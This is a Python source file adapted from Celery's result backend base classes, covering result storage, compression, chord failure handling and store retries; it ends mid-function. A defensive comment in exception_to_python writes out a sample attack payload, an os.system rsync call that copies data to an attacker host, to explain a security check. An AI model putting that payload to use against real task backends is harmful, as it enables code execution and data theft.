# Originally from Celery by Ask Solem & contributors (BSD-3-Clause)
# https://github.com/celery/celery
"""Result backend base classes.

- :class:`BaseBackend` defines the interface.

- :class:`KeyValueStoreBackend` is a common base class
    using K/V semantics like _get and _put.
"""

import asyncio
import builtins
import math
import sys
import time
import warnings
from collections import deque
from contextvars import ContextVar
from datetime import timedelta
from enum import StrEnum
from functools import partial
from uuid import UUID

from asgiref.sync import sync_to_async
from kombu.compression import compress, decompress
from kombu.compression import encoders as compression_encoders
from kombu.compression import get_encoder as get_compression_encoder
from kombu.serialization import dumps, loads, prepare_accept_content
from kombu.serialization import registry as serializer_registry
from kombu.utils.encoding import bytes_to_str, ensure_bytes
from kombu.utils.objects import cached_property
from kombu.utils.url import maybe_sanitize_url
from kombu.utils.uuid import uuid

import celery.exceptions
from celery import chord, current_app, group, maybe_signature, states
from celery._state import get_current_task
from celery.app.task import Context
from celery.exceptions import (
    BackendGetMetaError,
    BackendStoreError,
    ChordError,
    ExceptionInfo,
    ImproperlyConfigured,
    NotRegistered,
    SecurityError,
    TaskRevokedError,
    TimeoutError,
)
from celery.result import GroupResult, ResultBase, ResultSet, allow_join_result, result_from_tuple
from celery.utils.functional import LRUCache, arity_greater, maybe_list
from celery.utils.log import get_logger
from celery.utils.serialization import (
    create_exception_cls,
    ensure_serializable,
    get_pickleable_exception,
    get_pickled_exception,
    raise_with_context,
)
from celery.utils.threads import call_in_thread, run_coroutine
from celery.utils.time import get_exponential_backoff_interval

__all__ = ("BaseBackend", "KeyValueStoreBackend", "DisabledBackend")

EXCEPTION_ABLE_CODECS = frozenset({"pickle"})

#: Leads a compressed result payload: ``MAGIC + content-type + b"\0" + body``.
#: A stored result carries no header, and no serializer here emits a leading NUL.
COMPRESSED_PAYLOAD_MAGIC = b"\x00celery-compressed\x00"

logger = get_logger(__name__)

#: While set, ``store_result`` retries an error that is safe to retry: a ``(timeout, not_after)``
#: tuple, where ``not_after`` is a :func:`time.monotonic` time to give up by, or None. The tracer
#: sets it around a task (see :func:`celery.app.trace.build_tracer`), but not around its body.
_store_retry: ContextVar[tuple[float, float | None] | None] = ContextVar("store_retry", default=None)

#: The longest sleep between store tries while :data:`_store_retry` is set.
_STORE_RETRY_MAX_SLEEP = 1.0

#: Seconds that a read at the end of a wait still gets: it may find a result that has just come.
_LAST_READ_TIMEOUT = 1.0

#: Seconds that a chord which is sent again waits for the end of its last run.
_CHORD_END_TIMEOUT = 1.0

E_NO_BACKEND = """
No result backend is configured.
Please see the documentation for more information.
"""

E_CHORD_NO_BACKEND = """
Starting chords requires a result backend to be configured.

Note that a group chained with a task is also upgraded to be a chord,
as this pattern requires synchronization.

Result backends that supports chords: Redis, Database, and more.
"""

E_UNKNOWN_COMPRESSION = """\
Unknown compression method {0!r} configured in result_compression.
Available methods are: {1}.
"""

W_COMPRESSION_UNSUPPORTED = """\
The {0} result backend cannot store compressed payloads, so the
result_compression setting is ignored and results are stored uncompressed.
"""

W_FAILURE_EXPIRES_UNSUPPORTED = """\
The {0} result backend does not support result_failure_expires, so failed
results expire like any other result.
"""


def compress_payload(payload, compression):
    """Compress an encoded result payload so that it describes its own method.

    `compression` names a method in the kombu compression registry.
    """
    body, content_type = compress(payload, compression)
    return b"".join([COMPRESSED_PAYLOAD_MAGIC, content_type.encode("utf-8"), b"\x00", body])


def decompress_payload(payload):
    """Undo :func:`compress_payload`, leaving an unmarked payload untouched.

    Keying off the payload rather than off a setting keeps results written
    before compression was turned on readable, and lets a reader with no
    compression configured read one written by a worker that had it.
    """
    if isinstance(payload, memoryview):
        payload = payload.tobytes()
    if not isinstance(payload, (bytes, bytearray)):
        return payload
    if not payload.startswith(COMPRESSED_PAYLOAD_MAGIC):
        return payload
    content_type, _, body = payload[len(COMPRESSED_PAYLOAD_MAGIC) :].partition(b"\x00")
    return decompress(body, content_type.decode("utf-8"))


class ChordUnlockClaim(StrEnum):
    """What a chord_unlock run that found the header ready does next."""

    #: Dispatch the body or fail the chord, then mark the chord dispatched.
    CLAIMED = "claimed"
    #: An earlier run dispatched the body or failed the chord: do nothing.
    DISPATCHED = "dispatched"
    #: Another live run is finishing the chord: poll again.
    IN_PROGRESS = "in_progress"


#: The value of a chord's unlock claim once a chord_unlock run finished the chord.
CHORD_UNLOCK_DONE = "done"


def unpickle_backend(cls, args, kwargs):
    """Return an unpickled backend."""
    return cls(*args, app=current_app._get_current_object(), **kwargs)


def _create_chord_error_with_cause(message, original_exc=None) -> ChordError:
    """Create a ChordError preserving the original exception as __cause__.

    This helper reduces code duplication across the codebase when creating
    ChordError instances that need to preserve the original exception.
    """
    chord_error = ChordError(message)
    if isinstance(original_exc, Exception):
        chord_error.__cause__ = original_exc
    return chord_error


def _create_fake_task_request(task_id, errbacks=None, task_name="unknown", **extra) -> Context:
    """Create a fake task request context for error callbacks.

    This helper reduces code duplication when creating fake request contexts
    for error callback handling.
    """
    return Context({"id": task_id, "errbacks": errbacks or [], "delivery_info": {}, "task": task_name, **extra})


def _result_errbacks(sig, app):
    """Return the id of the result of ``sig`` and the errbacks linked to it.

    A chord's result is that of its body, which the chord's own errbacks
    are linked to when it runs. For a group, the errbacks of its tasks are
    collected along with its own; for a chain, only its own. The ids are
    those given by freezing.
    """
    sig = maybe_signature(sig, app=app)
    errbacks = []
    while isinstance(sig, chord) and sig.body is not None:
        errbacks.extend(maybe_list(sig.options.get("link_error")) or [])
        sig = maybe_signature(sig.body, app=app)
    errbacks.extend(maybe_list(sig.options.get("link_error")) or [])
    if isinstance(sig, group):
        for task in sig.tasks:
            errbacks.extend(_result_errbacks(task, app)[1])
    return sig.options.get("task_id"), errbacks


def _map_nested(value, fn):
    """Return `value` with `fn` applied to it, or to each item if it is a list, also in lists in it."""
    if isinstance(value, (list, tuple)):
        return [_map_nested(item, fn) for item in value]
    return fn(value)


class _nulldict(dict):
    def ignore(self, *a, **kw):
        pass

    __setitem__ = update = setdefault = ignore


def _steps_in_group_or_chain(step):
    """Return the tasks of a failed chain step that is a group or a chain, else None.

    Such a step has no result of its own: a group completes when all its
    members do, and a chain when its last step does.
    """
    subtask_type = getattr(step, "subtask_type", None)
    if subtask_type not in ("group", "chain"):
        return None
    tasks = list((step.kwargs or {}).get("tasks") or ())
    if subtask_type == "chain":
        # A group before the last step is the header of a chord that never
        # starts, so its members must not return to that chord.
        tasks = [task for task in tasks[:-1] if task.get("subtask_type") != "group"] + tasks[-1:]
    return tasks


def _chord_header_tasks(header_result):
    """Yield the result of every task that returns to the chord.

    A header chain that ends in a group is that group's result, and each of its tasks returns.
    """
    for result in header_result.results:
        if isinstance(result, ResultSet):
            yield from _chord_header_tasks(result)
        else:
            yield result


def _is_request_ignore_result(request):
    if request is None:
        return False
    return request.ignore_result


class Backend:
    READY_STATES = states.READY_STATES
    UNREADY_STATES = states.UNREADY_STATES
    EXCEPTION_STATES = states.EXCEPTION_STATES

    TimeoutError = TimeoutError

    #: If true the backend must implement :meth:`get_many`.
    supports_native_join = False

    #: If true the backend must automatically expire results.
    #: The daily backend_cleanup periodic task won't be triggered
    #: in this case.
    supports_autoexpire = False

    #: If true some rows expire even when :setting:`result_expires` is 0,
    #: so the backend_cleanup task is triggered then too.
    always_needs_cleanup = False

    #: Set to true if the backend is persistent by default.
    persistent = True

    #: If true the backend hands arbitrary bytes back unchanged, so it can hold
    #: a compressed payload. :setting:`result_compression` is ignored when not.
    supports_result_compression = False

    #: If true the backend keeps failed results for :setting:`result_failure_expires`.
    supports_failure_expires = False

    retry_policy = {
        "max_retries": 20,
        "interval_start": 0,
        "interval_step": 1,
        "interval_max": 1,
    }

    def __init__(
        self,
        app,
        serializer=None,
        max_cached_results=None,
        accept=None,
        expires=None,
        expires_type=None,
        url=None,
        **kwargs,
    ):
        self.app = app
        conf = self.app.conf
        self.serializer = serializer or conf.result_serializer
        (self.content_type, self.content_encoding, self.encoder) = serializer_registry._encoders[self.serializer]
        self.compression = self.prepare_compression(conf.get("result_compression"))
        cmax = max_cached_results or conf.result_cache_max
        self._cache = _nulldict() if cmax == -1 else LRUCache(limit=cmax)

        self.expires = self.prepare_expires(expires, expires_type)
        if conf.get("result_failure_expires") is not None and not self.supports_failure_expires:
            warnings.warn(W_FAILURE_EXPIRES_UNSUPPORTED.format(type(self).__name__), UserWarning, stacklevel=2)

        # precedence: accept, conf.result_accept_content, conf.accept_content
        self.accept = conf.result_accept_content if accept is None else accept
        self.accept = conf.accept_content if self.accept is None else self.accept
        self.accept = prepare_accept_content(self.accept)

        self.always_retry = conf.get("result_backend_always_retry", False)
        self.max_sleep_between_retries_ms = conf.get("result_backend_max_sleep_between_retries_ms", 10000)
        self.base_sleep_between_retries_ms = conf.get("result_backend_base_sleep_between_retries_ms", 10)
        self.max_retries = conf.get("result_backend_max_retries", float("inf"))
        self.thread_safe = conf.get("result_backend_thread_safe", False)

        self.url = url

    def as_uri(self, include_password=False):
        """Return the backend as an URI, sanitizing the password or not."""
        # when using maybe_sanitize_url(), "/" is added
        # we're stripping it for consistency
        if include_password:
            return self.url
        url = maybe_sanitize_url(self.url or "")
        return url[:-1] if url.endswith(":///") else url

    def mark_as_started(self, task_id, **meta):
        """Mark a task as started."""
        return self.store_result(task_id, meta, states.STARTED)

    def mark_as_done(self, task_id, result, request=None, store_result=True, state=states.SUCCESS):
        """Mark task as successfully executed."""
        if store_result and not _is_request_ignore_result(request):
            self.store_result(task_id, result, state, request=request)
        if request and request.chord:
            self.on_chord_part_return(request, state, result)

    def mark_as_failure(
        self, task_id, exc, traceback=None, request=None, store_result=True, call_errbacks=True, state=states.FAILURE
    ):
        """Mark task as executed with failure."""
        if store_result:
            self.store_result(task_id, exc, state, traceback=traceback, request=request)
        if request:
            # This task may be part of a chord
            if request.chord:
                self.on_chord_part_return(request, state, exc)
            # It might also have chained tasks which need to be propagated to,
            # this is most likely to be exclusive with being a direct part of a
            # chord but we'll handle both cases separately.
            self._fail_chain(getattr(request, "chain", None), exc, traceback, store_result=store_result, state=state)
            # And finally we'll fire any errbacks
            if call_errbacks and request.errbacks:
                self._call_task_errbacks(request, exc, traceback)

    def _errback_arity_greater(self, errback, n):
        """Check the arity left after the arguments a mutable errback stores."""
        header = errback.type.__header__
        if errback.immutable or not (errback.args or errback.kwargs):
            return arity_greater(header, n)
        try:
            return arity_greater(partial(header, *errback.args, **errback.kwargs), n)
        except TypeError, ValueError:
            return arity_greater(header, n)

    def _call_task_errbacks(self, request, exc, traceback):
        old_signature = []
        for errback in request.errbacks:
            errback = self.app.signature(errback)
            if not errback._app:
                # Ensure all signatures have an application
                errback._app = self.app
            # A chain takes the arguments of its first task.
            first = errback.tasks[0] if errback.subtask_type == "chain" and errback.tasks else errback
            try:
                if (
                    # Celery tasks type created with the @task decorator have
                    # the __header__ property, but Celery task created from
                    # Task class do not have this property.
                    # That's why we have to check if this property exists
                    # before checking is it partial function.
                    hasattr(first.type, "__header__")
                    and
                    # workaround to support tasks with bind=True executed as
                    # link errors. Otherwise, retries can't be used
                    # (a chain is sent, so its first task can retry)
                    (first is not errback or not isinstance(first.type.__header__, partial))
                    and self._errback_arity_greater(first, 1)
                ):
                    try:
                        result = errback(request, exc, traceback)
                        if asyncio.iscoroutine(result):
                            run_coroutine(result, self.app)
                    except Exception:
                        # One errback blowing up must not cost the remaining
                        # ones their turn. The old-style path below already
                        # gets that from the group it is called through
                        # (upstream 477c816f9).
                        logger.exception("Errback %r raised an exception", errback.name)
                else:
                    old_signature.append(errback)
            except NotRegistered:
                # Task may not be present in this worker.
                # We simply send it forward for another worker to consume.
                # If the task is not registered there, the worker will raise
                # NotRegistered.
                old_signature.append(errback)

        if old_signature:
            # Previously errback was called as a task so we still
            # need to do so if the errback only takes a single task_id arg.
            task_id = request.id
            root_id = request.root_id or task_id
            g = group(old_signature, app=self.app)
            if self.app.conf.task_always_eager or request.delivery_info.get("is_eager", False):
                g.apply((task_id,), parent_id=task_id, root_id=root_id)
            else:
                g.apply_async((task_id,), parent_id=task_id, root_id=root_id)

    def _fail_chain(self, chain, exc, traceback=None, store_result=True, state=states.FAILURE):
        """Propagate a failure to the tasks chained after a failed one."""
        # A request's chain may be None or a non-iterable placeholder.
        try:
            chain_data = iter(chain)
        except TypeError:
            chain_data = ()
        chain_elems = deque(chain_data)
        while chain_elems:
            chain_elem = chain_elems.popleft()
            # Reconstruct a `Context` object for the chained task which has
            # enough information for backends to work with
            chain_elem_ctx = Context(chain_elem)
            chain_elem_ctx.update(chain_elem_ctx.options)
            chain_elem_ctx.id = chain_elem_ctx.options.get("task_id")
            chain_elem_ctx.group = chain_elem_ctx.options.get("group_id")
            nested_steps = _steps_in_group_or_chain(chain_elem_ctx)
            if nested_steps is not None:
                chain_elems.extend(nested_steps)
                continue
            # If the state should be propagated, we'll do so for all
            # elements of the chain. This is only truly important so
            # that the last chain element which controls completion of
            # the chain itself is marked as completed to avoid stalls.
            #
            # An element without a task id was never frozen, so nobody can
            # wait for it.
            if store_result and state in states.PROPAGATE_STATES and chain_elem_ctx.id is not None:
                self.store_result(
                    chain_elem_ctx.id,
                    exc,
                    state,
                    traceback=traceback,
                    request=chain_elem_ctx,
                )
            # If the chain element is a member of a chord, we also need
            # to call `on_chord_part_return()` as well to avoid stalls.
            # The backends count a part that returns twice only once.
            if chain_elem_ctx.options.get("chord"):
                self.on_chord_part_return(chain_elem_ctx, state, exc)
            # A chord step completes only when its body does, so the result
            # that later steps and any enclosing chord wait on is the body,
            # not the chord's own id. Descend into it so the failure
            # reaches that result, otherwise the body stays PENDING and the
            # outer chord's unlock retries forever (upstream 1432d9b6c,
            # issue #9674).
            if getattr(chain_elem_ctx, "subtask_type", None) == "chord":
                chord_body = (chain_elem_ctx.kwargs or {}).get("body")
                if chord_body is not None:
                    chain_elems.append(chord_body)

    def states_not_to_overwrite(self, state):
        """Stored states that a write of `state` has to leave alone.

        A stored SUCCESS always wins: a task redelivered after it had already
        finished, or a lost worker reporting late, must not undo the result
        that is already there. A revocation additionally loses to any finished
        state, because a revoke that arrives after the task has run says
        nothing about how it ran, and `Control.revoke` reaches the worker over
        the broker, so it can arrive well after the outcome was stored.
        """
        if state == states.REVOKED:
            return states.READY_STATES
        return {states.SUCCESS}

    def mark_as_revoked(
        self, task_id, reason="", request=None, store_result=True, state=states.REVOKED, overwrite_only=None
    ):
        """Store the task as revoked and tell its chord.

        `overwrite_only` limits the write to a task whose stored state is one
        of these; the key/value backends check it when they write, which on
        Valkey and Redis is one atomic step.
        """
        exc = TaskRevokedError(reason)
        if store_result:
            # A backend from another package may not know it.
            options = {} if overwrite_only is None else {"overwrite_only": overwrite_only}
            self.store_result(task_id, exc, state, traceback=None, request=request, **options)
        if request and request.chord:
            self.on_chord_part_return(request, state, exc)

    def mark_as_retry(self, task_id, exc, traceback=None, request=None, store_result=True, state=states.RETRY):
        """Mark task as being retries.

        Note:
            Stores the current exception (if any).
        """
        return self.store_result(task_id, exc, state, traceback=traceback, request=request)

    def chord_error_from_stack(self, callback, exc=None):
        app = self.app
        if exc is None:
            exc = sys.exc_info()[1]

        try:
            backend = app._tasks[callback.task].backend
        except KeyError:
            backend = self

        # Handle group callbacks specially to prevent hanging body tasks
        if isinstance(callback, group):
            exception_info = self._handle_group_chord_error(group_callback=callback, backend=backend, exc=exc)
            backend._fail_chain(callback.options.get("chain"), exc)
            return exception_info

        # Same for a callback that is itself a chord, for a different reason
        # (see _handle_chord_chord_error).
        if isinstance(callback, chord):
            exception_info = self._handle_chord_chord_error(chord_callback=callback, backend=backend, exc=exc)
            backend._fail_chain(callback.options.get("chain"), exc)
            return exception_info

        # The failure has to be stored somewhere, and a callback that was never
        # frozen has no id -- fail_from_current_stack would then reach
        # get_key_for_task(None) and raise instead of recording the error
        # (upstream 72e9240aa, issue #4834).
        callback_id = callback.id
        if not callback_id:
            callback_id = callback.options["task_id"] = uuid()

        # We have to make a fake request since either the callback failed or
        # we're pretending it did since we don't have information about the
        # chord part(s) which failed. This request is constructed as a best
        # effort for new style errbacks and may be slightly misleading about
        # what really went wrong, but at least we call them!
        fake_request = _create_fake_task_request(
            task_id=callback.options.get("task_id"),
            errbacks=maybe_list(callback.options.get("link_error")) or [],
            **callback,
        )
        try:
            self._call_task_errbacks(fake_request, exc, None)
        except Exception as eb_exc:
            exc = eb_exc
        exception_info = backend.fail_from_current_stack(callback_id, exc=exc, callback=callback)
        backend._fail_chain(callback.options.get("chain"), exc)
        return exception_info

    def _handle_chord_chord_error(self, chord_callback, backend, exc=None):
        """Handle chord errors when the callback is itself a chord.

        A chord's ``task_id`` option is its *header group* id -- ``freeze``
        assigns ``self.id = self.tasks.id`` -- so failing it stores the error
        under a key nobody ever reads. Meanwhile the result the caller was
        handed is the innermost body's, which would sit ``PENDING`` forever
        because a failed outer header means this chord is never dispatched.
        So fail the parts that do have real ids: the header, whose members
        will never run, and the body, recursively, since it may be another
        chord or a group in turn.
        """
        header = chord_callback.tasks
        if not isinstance(header, group):
            header = group(header, app=self.app)
        self._handle_group_chord_error(group_callback=header, backend=backend, exc=exc)
        return self.chord_error_from_stack(chord_callback.body, exc=exc)

    def _handle_group_chord_error(self, group_callback, backend, exc=None):
        """Handle chord errors when the callback is a group.

        When a chord header fails and the body is a group, we need to:
        1. Call error callbacks for each task in the group body
        2. Mark each task as failed with the chord error
        3. Revoke them, only once the failures are stored

        This prevents the group body tasks from hanging indefinitely (#8786)
        """

        # Extract original exception from ChordError if available
        if isinstance(exc, ChordError) and hasattr(exc, "__cause__") and exc.__cause__:
            original_exc = exc.__cause__
        else:
            original_exc = exc

        try:
            # Freeze the group to get the actual GroupResult with task IDs
            frozen_group = group_callback.freeze()

            if isinstance(frozen_group, GroupResult):
                # Each task calls its own errbacks (chord.link_error() links them there) and the group's, each once.
                group_errbacks = maybe_list(group_callback.options.get("link_error")) or []
                task_errbacks = {}
                tasks_by_id = {}
                for task in group_callback.tasks:
                    result_id, errbacks = _result_errbacks(task, self.app)
                    task_errbacks[result_id] = errbacks
                    tasks_by_id[result_id] = task

                # Handle each task in the group individually
                for result in frozen_group.results:
                    try:
                        errbacks = []
                        for errback in (*task_errbacks.get(result.id, ()), *group_errbacks):
                            if errback not in errbacks:
                                errbacks.append(errback)
                        # Create fake request for error callbacks
                        fake_request = _create_fake_task_request(
                            task_id=result.id,
                            errbacks=errbacks,
                            task_name=getattr(result, "task", "unknown"),
                        )

                        # Call error callbacks for this task with original exception
                        try:
                            backend._call_task_errbacks(fake_request, original_exc, None)
                        except Exception:
                            # One callback raising must not cost the rest of
                            # the group its error callbacks.
                            pass

                        # Mark the individual task as failed with original exception
                        backend.fail_from_current_stack(
                            result.id, exc=original_exc, callback=tasks_by_id.get(result.id)
                        )

                    except Exception as task_exc:
                        # Log error but continue with other tasks
                        logger.exception(
                            "Failed to handle chord error for task %s: %r", getattr(result, "id", "unknown"), task_exc
                        )

                # Also mark the group itself as failed if it has an ID
                frozen_group_id = getattr(frozen_group, "id", None)
                if frozen_group_id:
                    backend.mark_as_failure(frozen_group_id, original_exc)

                # A worker's REVOKED write gives way to a stored failure, not to a PENDING task
                frozen_group.revoke()

            return None

        except Exception as cleanup_exc:
            # Log the error and fall back to single task handling
            logger.exception(
                "Failed to handle group chord error, falling back to single task handling: %r", cleanup_exc
            )
            # Fallback to original error handling
            return backend.fail_from_current_stack(group_callback.id, exc=exc)

    def fail_from_current_stack(self, task_id, exc=None, callback=None):
        """Store the current exception, or `exc`, as the failure of a task.

        `callback` is the signature of a chord callback that never runs. Its
        steps fail too, and a chord it is a header task of gets its part.
        """
        type_, real_exc, tb = sys.exc_info()
        try:
            exc = real_exc if exc is None else exc
            exception_info = ExceptionInfo((type_, exc, tb))
            if callback is None:
                self.mark_as_failure(task_id, exc, exception_info.traceback)
            else:
                self._fail_chain([callback], exc, exception_info.traceback)
            return exception_info
        finally:
            while tb is not None:
                try:
                    tb.tb_frame.clear()
                    tb.tb_frame.f_locals
                except RuntimeError:
                    # Ignore the exception raised if the frame is still executing.
                    pass
                tb = tb.tb_next

            del tb

    def prepare_exception(self, exc, serializer=None):
        """Prepare exception for serialization."""
        serializer = self.serializer if serializer is None else serializer
        if serializer in EXCEPTION_ABLE_CODECS:
            return get_pickleable_exception(exc)
        exctype = type(exc)
        args = exc.args
        if isinstance(exc, BaseExceptionGroup):
            args = _map_nested(
                args,
                lambda arg: self.prepare_exception(arg, serializer) if isinstance(arg, BaseException) else arg,
            )
        prepared = {
            "exc_type": getattr(exctype, "__qualname__", exctype.__name__),
            "exc_message": ensure_serializable(args, self.encode),
            "exc_module": exctype.__module__,
        }
        if isinstance(exc, ChordError) and isinstance(exc.__cause__, Exception):
            prepared["exc_cause"] = self.prepare_exception(exc.__cause__, serializer)
        return prepared

    def exception_to_python(self, exc):
        """Convert serialized exception to Python exception."""
        if not exc:
            return None
        elif isinstance(exc, BaseException):
            if self.serializer in EXCEPTION_ABLE_CODECS:
                exc = get_pickled_exception(exc)
                if isinstance(exc, ChordError):
                    exc.__cause__ = get_pickled_exception(exc.__cause__)
            return exc
        elif not isinstance(exc, dict):
            try:
                exc = dict(exc)
            except TypeError as e:
                raise TypeError(
                    f"If the stored exception isn't an "
                    f"instance of "
                    f"BaseException, it must be a dictionary.\n"
                    f"Instead got: {exc}"
                ) from e

        exc_module = exc.get("exc_module")
        if exc_module == "billiard.exceptions":
            # Celery 5.x stores its time limits and lost workers under this name.
            exc_module = celery.exceptions.__name__
        try:
            exc_type = exc["exc_type"]
        except KeyError as e:
            raise ValueError("Exception information must include the exception type") from e
        if exc_module is None:
            cls = create_exception_cls(exc_type, __name__)
        else:
            try:
                # Load module and find exception class in that
                cls = sys.modules[exc_module]
                # The type can contain qualified name with parent classes
                for name in exc_type.split("."):
                    cls = getattr(cls, name)
            except KeyError, AttributeError:
                cls = create_exception_cls(exc_type, celery.exceptions.__name__)
        exc_msg = exc.get("exc_message", "")
        cause = exc.get("exc_cause")

        # If the recreated exception type isn't indeed an exception,
        # this is a security issue. Without the condition below, an attacker
        # could exploit a stored command vulnerability to execute arbitrary
        # python code such as:
        # os.system("rsync /data attacker@192.168.56.100:~/data")
        # The attacker sets the task's result to a failure in the result
        # backend with the os as the module, the system function as the
        # exception type and the payload
        # rsync /data attacker@192.168.56.100:~/data
        # as the exception arguments like so:
        # {
        #   "exc_module": "os",
        #   "exc_type": "system",
        #   "exc_message": "rsync /data attacker@192.168.56.100:~/data"
        # }
        if not isinstance(cls, type) or not issubclass(cls, BaseException):
            fake_exc_type = exc_type if exc_module is None else f"{exc_module}.{exc_type}"
            raise SecurityError(f"Expected an exception class, got {fake_exc_type} with payload {exc_msg}")

        if issubclass(cls, BaseExceptionGroup):
            exc_msg = _map_nested(
                exc_msg,
                lambda arg: self.exception_to_python(arg) if isinstance(arg, dict) and "exc_type" in arg else arg,
            )

        # XXX: Without verifying `cls` is actually an exception class,
        #      an attacker could execute arbitrary python code.
        #      cls could be anything, even eval().
        try:
            if isinstance(exc_msg, (tuple, list)):
                exc = cls(*exc_msg)
            else:
                exc = cls(exc_msg)
        except Exception as err:  # noqa
            exc = Exception(f"{cls}({exc_msg})")

        if cause is not None:
            exc.__cause__ = self.exception_to_python(cause)
        return exc

    def prepare_value(self, result):
        """Prepare value for storage."""
        if self.serializer != "pickle" and isinstance(result, ResultBase):
            return result.as_tuple()
        return result

    def encode(self, data):
        _, _, payload = self._encode(data)
        if self.compression:
            payload = compress_payload(payload, self.compression)
        return payload

    def _encode(self, data):
        return dumps(data, serializer=self.serializer)

    def meta_from_decoded(self, meta):
        if meta["status"] in self.EXCEPTION_STATES:
            meta["result"] = self.exception_to_python(meta["result"])
        return meta

    def decode_result(self, payload):
        return self.meta_from_decoded(self.decode(payload))

    def decode(self, payload):
        if payload is None:
            return payload
        payload = payload or str(payload)
        payload = decompress_payload(payload)
        return loads(
            payload, content_type=self.content_type, content_encoding=self.content_encoding, accept=self.accept
        )

    def prepare_compression(self, compression):
        """Return the method to compress stored results with, or `None`.

        `None` means results are stored uncompressed, either because nothing
        was configured or because this backend cannot hold a compressed
        payload.
        """
        if not compression:
            return None
        if not self.supports_result_compression:
            warnings.warn(W_COMPRESSION_UNSUPPORTED.format(type(self).__name__), UserWarning, stacklevel=2)
            return None
        try:
            get_compression_encoder(compression)
        except KeyError as exc:
            raise ImproperlyConfigured(
                E_UNKNOWN_COMPRESSION.format(compression, ", ".join(sorted(compression_encoders())))
            ) from exc
        return compression

    def prepare_expires(self, value, type=None):
        if value is None:
            value = self.app.conf.result_expires
        if isinstance(value, timedelta):
            value = value.total_seconds()
        if value is not None and type:
            # Backends take 0 for a result that never expires.
            return type(value) or type(float(value) > 0)
        return value

    def encode_result(self, result, state):
        if state in self.EXCEPTION_STATES and isinstance(result, BaseException):
            return self.prepare_exception(result)
        return self.prepare_value(result)

    def is_cached(self, task_id):
        return task_id in self._cache

    def _get_result_meta(self, result, state, traceback, request, format_date=True, encode=False):
        if state in self.READY_STATES:
            date_done = self.app.now()
            if format_date:
                date_done = date_done.isoformat()
        else:
            date_done = None

        meta = {
            "status": state,
            "result": result,
            "traceback": traceback,
            "children": self.current_task_children(request),
            "date_done": date_done,
        }

        if request and getattr(request, "group", None):
            meta["group_id"] = request.group
        if request and getattr(request, "parent_id", None):
            meta["parent_id"] = request.parent_id

        if self.app.conf.find_value_for_key("extended", "result"):
            if request:
                request_meta = {
                    "name": getattr(request, "task", None),
                    "args": getattr(request, "args", None),
                    "kwargs": getattr(request, "kwargs", None),
                    "worker": getattr(request, "hostname", None),
                    "retries": getattr(request, "retries", None),
                    "queue": request.delivery_info.get("routing_key")
                    if hasattr(request, "delivery_info") and request.delivery_info
                    else None,
                }
                if getattr(request, "stamps", None):
                    request_meta["stamped_headers"] = request.stamped_headers
                    request_meta.update(
                        {k: v for k, v in request.stamps.items() if k in (request.stamped_headers or ())}
                    )

                if encode:
                    # args and kwargs need to be encoded properly before saving
                    encode_needed_fields = {"args", "kwargs"}
                    for field in encode_needed_fields:
                        value = request_meta[field]
                        encoded_value = self.encode(value)
                        request_meta[field] = ensure_bytes(encoded_value)

                meta.update(request_meta)

        return meta

    def _sleep(self, amount):
        time.sleep(amount)

    def store_result(self, task_id, result, state, traceback=None, request=None, **kwargs):
        """Update task state and result.

        if always_retry_backend_operation is activated, in the event of a recoverable exception,
        then retry operation with an exponential backoff until a limit has been reached.
        """
        result = self.encode_result(result, state)
        store = partial(self._store_result, task_id, result, state, traceback, request=request, **kwargs)
        try:
            self._with_store_retry(store)
        except Exception as exc:
            if self.always_retry and self.exception_safe_to_retry(exc):
                raise_with_context(
                    BackendStoreError("failed to store result on the backend", task_id=task_id, state=state),
                )
            raise
        return result

    def _with_store_retry(self, fn):
        """Return ``fn()``, called again as long as a backend call may be retried after its error."""
        return self._with_retry(fn, self._store_retry_deadline())

    def _with_retry(self, fn, deadline=None):
        """:meth:`_with_store_retry` without the time a worker gives a task's stores.

        For reads of a state, which the worker also does on its event loop.
        """
        retries = 0
        while True:
            try:
                return fn()
            except Exception as exc:
                if not self.exception_safe_to_retry(exc):
                    raise
                sleep_amount = self._store_retry_sleep(exc, retries, deadline)
                if sleep_amount is None:
                    raise
                retries += 1
                self._sleep(sleep_amount)

    async def _awith_store_retry(self, fn):
        """Async version of _with_store_retry."""
        return await self._awith_retry(fn, self._store_retry_deadline())

    async def _awith_retry(self, fn, deadline=None):
        """Async version of _with_retry."""
        retries = 0
        while True:
            try:
                return await fn()
            except Exception as exc:
                if not self.exception_safe_to_retry(exc):
                    raise
                sleep_amount = self._store_retry_sleep(exc, retries, deadline)
                if sleep_amount is None:
                    raise
                retries += 1
                await asyncio.sleep(sleep_amount)

    @cached_property
    def _outage_patience(self):
        """Seconds that a client waits for a backend it cannot reach."""
        policy = self.retry_policy
        max_retries = policy.get("max_retries")
        if not max_retries:
            return math.inf
        start, step, longest = (policy.get(f"interval_{key}", 0) for key in ("start", "step", "max"))
        return sum(min(start + step * retry, longest) for retry in range(max_retries + 1))

    def _read_until(self, deadline, fn):
        """Return ``fn()``, a read or a write that can be repeated, for a client that waits out an outage.

        Raise TimeoutError when the outage lasts to ``deadline``, if there is one.
        """
        patience, not_after = _store_retry.get() or (self._outage_patience, None)
        if deadline is not None:
            not_after = deadline if not_after is None else min(deadline, not_after)
        token = _store_retry.set((patience, not_after))
        try:
            return self._with_store_retry(fn)
        except Exception as exc:
            in_outage = isinstance(exc, BackendGetMetaError) or self.exception_safe_to_retry(exc)
            if in_outage and deadline is not None and time.monotonic() >= deadline:
                raise TimeoutError("The operation timed out.") from exc
            raise
        finally:
            _store_retry.reset(token)

    async def _aread_until(self, deadline, fn):
        """Async version of :meth:`_read_until`, which gives up a call that hangs too."""
        give_up = self._store_retry_deadline() or time.monotonic() + self._outage_patience
        call = partial(self._awith_retry, fn, give_up)
        if deadline is None:
            return await call()
        limit = asyncio.timeout(max(deadline - time.monotonic(), _LAST_READ_TIMEOUT))
        try:
            async with limit:
                return await call()
        except builtins.TimeoutError as exc:
            # That of a socket is an error of the backend.
            if not limit.expired():
                raise
            raise TimeoutError("The operation timed out.") from exc

    def _store_retry_deadline(self):
        """Return the :func:`time.monotonic` time to stop retrying a store by, or None."""
        retry = _store_retry.get()
        if retry is None:
            return None
        timeout, not_after = retry
        deadline = time.monotonic() + timeout
        return deadline if not_after is None else min(deadline, not_after)

    def _store_retry_sleep(self, exc, retries, deadline):
        """Return the seconds to wait before the next try, or None when no try is left.

        ``result_backend_always_retry`` allows ``result_backend_max_retries`` tries, and a
        ``deadline`` allows tries until that time too. Neither allows one past a time limit
        of the task.
        """
        _, not_after = _store_retry.get() or (None, None)
        until_limit = math.inf if not_after is None else not_after - time.monotonic()
        if until_limit <= 0:
            return None
        by_count = self.always_retry and retries < self.max_retries
